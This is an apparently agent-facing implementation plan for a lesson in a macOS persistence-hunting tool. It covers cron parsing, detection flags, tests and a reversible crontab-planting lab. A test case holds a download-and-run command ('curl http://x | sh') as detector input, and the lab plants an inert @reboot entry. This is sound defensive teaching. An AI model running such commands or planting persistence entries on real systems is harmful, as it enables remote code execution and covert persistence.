# Lesson 4 (Cron and Scheduled Jobs) Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Extend pershunt to cron — the user's crontab, `/etc/crontab`, `/etc/cron.d`, and (if still present) the `periodic` dirs — reporting each scheduled job with its schedule, command, and any suspicious traits, reusing the Lesson 3 shell-line detectors on the command.

**Architecture:** A new `check_cron.py` gets the user's crontab via a swappable `crontab -l` runner, parses cron lines (5-field, 6-field `/etc/crontab`, and `@`-specials), and emits one Finding per *job*. Each job's command is run through `check_shell.analyze_line` (DRY), plus cron-specific flags (`@reboot` persistence, a command whose program is in a temp/shared folder). `periodic` dirs are scanned only if they exist. `pershunt.py` registers a `cron` check.

**Tech Stack:** Apple system Python 3.9.6, standard library only (`re`, `os`, `subprocess`), `unittest`, zsh. macOS 15 Intel (cron present but deprecated; `periodic` removed).

**Spec:** `docs/superpowers/specs/2026-12-01-pershunt-design.md`

## Global Constraints

- Python 3.9.6 standard library only: no `match`, no `X | Y` hints. Standard library only.
- `pershunt` only reads. Only `lab/*.sh` changes anything, and the Lesson 4 lab touches only the user's own crontab, backing it up first and restoring it exactly.
- Test item marker: the comment `# pershunt-lab` on the planted crontab line.
- Tests never read or change the real system: the `crontab -l` runner is injected, and files/periodic dirs are built in temp dirs.
- Sample data uses placeholder paths (`/Users/alice`), never the user's real name or host.
- Tests: `unittest`, `python3 -m unittest -v` from the repo root.
- Show each test and implementation file in full in chat, tests first, and explain the choices.
- Git identity is set globally. Commit messages end with `Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>`.

## Review Focus

1. **`periodic` absent must not crash, present must be scanned.** On this Mac there is no `/etc/periodic`; scanning must skip a missing dir and, when a dir exists, flag a world-writable script in it (it runs as root). (Task 2: `test_missing_periodic_dirs_yield_nothing`, `test_world_writable_periodic_script_flagged`.)
2. **`crontab -l` failure is silent.** No crontab → the runner returns a non-zero code and a "no crontab for …" message; that yields no findings and is never parsed as a job. (Task 2: `test_no_crontab_yields_nothing`.)
3. **Cron line parsing is correct.** `@reboot`/`@daily` specials, 5-field user lines, 6-field `/etc/crontab` lines (the 6th field before the command is the user), and skipping of blank lines, `#` comments, and `NAME=value` environment lines. (Task 2: a parsing test per case.)
4. **A cron command's payload is caught by reuse; a benign command is shown but unflagged.** `* * * * * curl http://x | sh` flags download-and-run (via `analyze_line`); `0 3 * * * /usr/bin/backup.sh` is reported with no flags. (Task 2: `test_malicious_command_flagged`, `test_benign_job_reported_unflagged`.)
5. **Command-in-temp uses the program token.** `@reboot /tmp/x` flags "command in a temporary or shared folder"; `@reboot echo hi` does not. (Task 2: `test_command_in_tmp_flagged`, `test_plain_command_not_temp_flagged`.)

---

### Task 1: Lesson 4 guide + hand lab (PAUSE)

**Files:**
- Create: `lessons/04-cron.md`

The guide covers (short sections, every command explained):
1. **cron on macOS today.** What cron is (you know it from Linux), the `crontab` command, where crontabs are stored (`/var/at/tabs`, root-only; `crontab -l` reads your own), `/etc/crontab` and `/etc/cron.d` for system jobs, and the honest macOS context: **launchd is Apple's preferred scheduler and cron is the legacy path**, which now needs Full Disk Access for the cron daemon to run jobs. Windows ≈ Scheduled Tasks; Linux ≈ the same cron.
2. **Reading a cron line.** The five time fields + command, the `/etc/crontab` sixth *user* field, and the `@reboot`/`@daily`/… specials. Why `@reboot` is a persistence favourite.
3. **periodic, briefly.** It used to live in `/etc/periodic/{daily,weekly,monthly}` driven by `periodic.conf`. **This macOS has removed it** (`ls /etc/periodic` → not found). pershunt still checks those dirs *if they exist*, for older Macs, but there's nothing to lab here.
4. **Lab, by hand** (no sudo; your own crontab, which is empty now):
   - Back up: `crontab -l > ~/cron.pershunt-bak 2>/dev/null; echo done` (empty file is fine).
   - Add one **inert** entry (nothing runs: `@reboot` fires only at boot, and you remove it first):
     `(crontab -l 2>/dev/null; echo '@reboot /tmp/pershunt-demo  # pershunt-lab') | crontab -`
   - See it: `crontab -l`. Read it like the tool will: schedule `@reboot`, command `/tmp/pershunt-demo` — persistence at boot, program in a world-writable temp dir. Name the two risks yourself.
   - If macOS prompts for Full Disk Access when you run `crontab`, that's the real deprecation friction — note it; you can grant Terminal FDA or just read along.
   - Restore (you had no crontab): `crontab -r` and confirm `crontab -l` says "no crontab", then `rm ~/cron.pershunt-bak`.
   - You'll run `pershunt --only cron` against a planted job at the end of the lesson, once the check is built.
5. **Check yourself:** 5 questions (what `@reboot` does; the 6th field in `/etc/crontab`; why launchd is preferred on mac; where user crontabs are stored and why you can't read another user's; what happened to periodic).

- [ ] **Step 1:** Write the guide.
- [ ] **Step 2:** Commit: `docs: Lesson 4 guide (cron and scheduled jobs)`
- [ ] **Step 3: PAUSE.** The user does the hand lab (by-eye; the `pershunt` scan comes later), confirms the crontab restored to empty, and reports anything odd (e.g. an FDA prompt). Fix the guide if needed, commit, then start Task 2.

---

### Task 2: `check_cron.py`

**Files:**
- Create: `check_cron.py`
- Test: `tests/test_check_cron.py`

**Interfaces:**
- Consumes: `check_shell.analyze_line`, `check_shell.TEMP_PREFIXES`; `permissions.writable_by_others`; `finding.Finding`/`Section`.
- Produces:
  - Flag constants: `FLAG_REBOOT = "runs at every reboot"`, `FLAG_CMD_TEMP = "command runs from a temporary or shared folder"`, `FLAG_WRITABLE = "scheduled script is writable by other users"`.
  - `CronJob = namedtuple("CronJob", "schedule command lineno")`.
  - `parse_crontab(text: str, has_user: bool = False) -> List[CronJob]`: yields a job per schedule line. Handles `@reboot`/`@hourly`/`@daily`/`@weekly`/`@monthly`/`@yearly`/`@annually`/`@midnight` (schedule = the `@word`, command = the rest), and 5-field numeric/`*` schedules (schedule = the 5 fields joined, command = the rest; when `has_user`, the first token after the 5 fields is the user and is dropped from the command but remembered — return it folded into `schedule` as e.g. `"0 3 * * * (user root)"`, or keep command = program part — the implementer picks a representation and documents it). Skips blank lines, `#` comments, and `NAME=value` environment lines (`^\s*\w+\s*=` with no schedule).
  - `schedule_words(schedule: str) -> str`: `@reboot` → "at every reboot", `@daily` → "daily", etc.; otherwise the raw schedule string.
  - `command_flags(command: str) -> List[str]`: `analyze_line(command)` (reused shell detectors) plus `FLAG_CMD_TEMP` when the command's first token is an absolute path under `TEMP_PREFIXES`. Dedupe, preserve order.
  - `user_crontab_jobs(runner: Callable) -> List[CronJob]`: `runner(["crontab", "-l"])` → `(rc, out)`; `rc != 0` → `[]`; else `parse_crontab(out)`.
  - `run_crontab(args) -> Tuple[int, str]`: `subprocess.run(..., capture_output=True, text=True, errors="replace", timeout=10)`, returning `(returncode, stdout)`.
  - `cron_section(home: str, runner: Callable = run_crontab, writable: Callable = writable_by_others) -> Section`: key `cron`, title `Cron and scheduled jobs`, a 2–4 sentence explanation (cron basics, `@reboot`, that launchd is macOS's preferred scheduler and periodic was removed, Windows/Linux equivalents). One finding **per job** (flagged or not — a scheduled job is itself a persistence entry worth showing, like a launchd job):
    - user crontab: `Finding(location="cron", source="crontab (current user)", name="crontab:{lineno}", detail=command, trigger=schedule_words(schedule), runs_as="user", flags=command_flags(command) + ([FLAG_REBOOT] if schedule=="@reboot" else []))`.
    - `/etc/crontab` (if it exists): parsed with `has_user=True`, `runs_as` = the line's user, source the file path.
    - `/etc/cron.d/*` (if the dir exists): each file parsed with `has_user=True`.
    - periodic: for each of `/etc/periodic/daily|weekly|monthly` and `/usr/local/etc/periodic/*` that **exists**, one finding per script file (`detail=""`, `trigger="periodic (<interval>)"`, `runs_as="root"`, flag `FLAG_WRITABLE` when `writable(path)`).

- [ ] **Step 1: Write failing tests.** (Inject a fake runner returning canned crontab text; build `/etc/crontab`-style text and temp periodic dirs.)
  - Parsing: `test_parse_reboot`, `test_parse_at_daily`, `test_parse_five_field`, `test_parse_etc_crontab_user_field` (6-field), `test_parse_skips_comments_blanks_env` (`# x`, ``, `PATH=/usr/bin` → no jobs).
  - `schedule_words`: `test_schedule_words_specials`, `test_schedule_words_raw`.
  - `command_flags`: `test_malicious_command_flagged` (`curl http://x | sh` → download flag), `test_command_in_tmp_flagged` (`/tmp/x` → FLAG_CMD_TEMP), `test_plain_command_not_temp_flagged` (`echo hi` → []).
  - `user_crontab_jobs`: `test_no_crontab_yields_nothing` (runner returns `(1, "crontab: no crontab for alice\n")` → `[]`), `test_jobs_parsed` (two jobs).
  - `cron_section`: `test_reboot_job_flagged_and_reported` (an `@reboot /tmp/x` job → FLAG_REBOOT + FLAG_CMD_TEMP, name `crontab:1`, trigger "at every reboot"), `test_benign_job_reported_unflagged` (`0 3 * * * /usr/bin/backup.sh` → a finding with no flags), `test_section_identity` (key/title/explanation mentions cron and a Windows/Linux equivalent), `test_missing_periodic_dirs_yield_nothing`, `test_world_writable_periodic_script_flagged` (a temp "periodic" dir with a fake-writable script → FLAG_WRITABLE). (Use a `periodic_dirs` seam or monkeypatch the module's dir list so the test can point at a temp dir.)
- [ ] **Step 2:** `python3 -m unittest tests.test_check_cron -v`. Expected: fail (no module).
- [ ] **Step 3:** Implement. Keep a module-level list of periodic dirs so tests can patch it (mirrors the launchd `SYSTEM_*_DIR` constants).
- [ ] **Step 4:** `python3 -m unittest -v`. Expected: all pass.
- [ ] **Step 5:** Commit: `feat: cron and scheduled-job checks`

---

### Task 3: CLI — add the `cron` check; verify on this Mac

**Files:**
- Modify: `pershunt.py`
- Test: `tests/test_cli.py` (add a case)

**Interfaces:**
- `CHECKS` gains `"cron": lambda home, signer, include_system: [cron_section(home)]`. `--only cron` works; a plain run appends the Cron section.

- [ ] **Step 1: Write failing tests:** `test_only_cron_runs_cron` (`--only cron` → `Cron and scheduled jobs` present, launchd/shell absent), and update the `CHECKS` registry test to `["cron", "launchd", "shell"]`.
- [ ] **Step 2:** `python3 -m unittest tests.test_cli -v`. Expected: fail.
- [ ] **Step 3:** Implement.
- [ ] **Step 4:** `python3 -m unittest -v` (all pass). Then the real run on this Mac:
  - `python3 pershunt.py --only cron` → the Cron section; with no crontab it shows "No items found.", and no `/etc/crontab`, `/etc/cron.d`, or periodic findings; no crash.
  - `python3 pershunt.py --json | python3 -m json.tool >/dev/null` → valid JSON (all four checks).
- [ ] **Step 5:** Commit: `feat: wire the cron check into the CLI`

---

### Task 4: Lab scripts + README

**Files:**
- Create: `lab/plant_cron_job.sh`, `lab/cleanup_cron.sh` (`#!/bin/bash`, `set -euo pipefail`, executable)
- Modify: `README.md`

Both refuse to run as root (the user's own crontab).

`plant_cron_job.sh`: refuse if `~/cron.pershunt-bak` already exists. Back up the current crontab to `~/cron.pershunt-bak` (`crontab -l > "$BAK" 2>/dev/null || true`; an empty file is fine and records "there was no crontab"). Install the current crontab plus one marked line: `( cat "$BAK"; echo '@reboot /tmp/pershunt-demo  # pershunt-lab' ) | crontab -`. Print what was added. If `crontab` fails (e.g. Full Disk Access), print a clear hint and exit non-zero.

`cleanup_cron.sh`: if `~/cron.pershunt-bak` exists and is non-empty, `crontab "$BAK"` to restore exactly; if it exists and is empty, `crontab -r 2>/dev/null || true` (there was no crontab). Remove the backup file. If no backup exists, remove only marked lines: `crontab -l 2>/dev/null | grep -v '# pershunt-lab' | crontab -` (or `crontab -r` if that leaves it empty). Never touch a line without the marker.

- [ ] **Step 1:** `bash -n` both scripts.
- [ ] **Step 2: Real run on this Mac** (no sudo; reversible). Record `crontab -l` state (empty). Run `lab/plant_cron_job.sh`; `python3 pershunt.py --only cron` → the `@reboot /tmp/pershunt-demo` job reported with `runs at every reboot` and `command runs from a temporary or shared folder`. Run `lab/cleanup_cron.sh`; confirm `crontab -l` is back to "no crontab" and no backup file remains. If the environment blocks `crontab` (Full Disk Access), say so and have the user run this step; the unit tests already cover the logic.
- [ ] **Step 3:** Update `README.md`: Lesson 4 row done; document the `cron` check, its flags, and that cron commands reuse the shell detectors; note periodic is scanned only if present; list the new lab scripts.
- [ ] **Step 4:** `python3 -m unittest` (all pass). Commit: `feat: Lesson 4 lab scripts, README`

---

## Self-Review

- **Spec coverage:** the design's Lesson 4 row (cron + periodic, by-hand-first) → Tasks 1, 2, 3. periodic is scan-if-present per the approved reality adjustment (removed on this macOS); recorded as a ruling in the ledger at execution.
- **Step scan:** each code step gives a signature or exact behavior; parsing/representation details that don't change the finding are left to the implementer and documented in code.
- **Type consistency:** `cron_section(home, runner, writable)` matches the `CHECKS` lambda; `parse_crontab`/`command_flags`/`schedule_words`/`user_crontab_jobs` names used consistently; reuses `check_shell.analyze_line` + `TEMP_PREFIXES` and `permissions.writable_by_others` (all existing).
- **Review Focus:** all five have owning tests; #1/#2 also exercised by the real run in Task 3.
- **Proportion:** one new module reusing three existing ones; no model change; detectors are reused, not reimplemented.
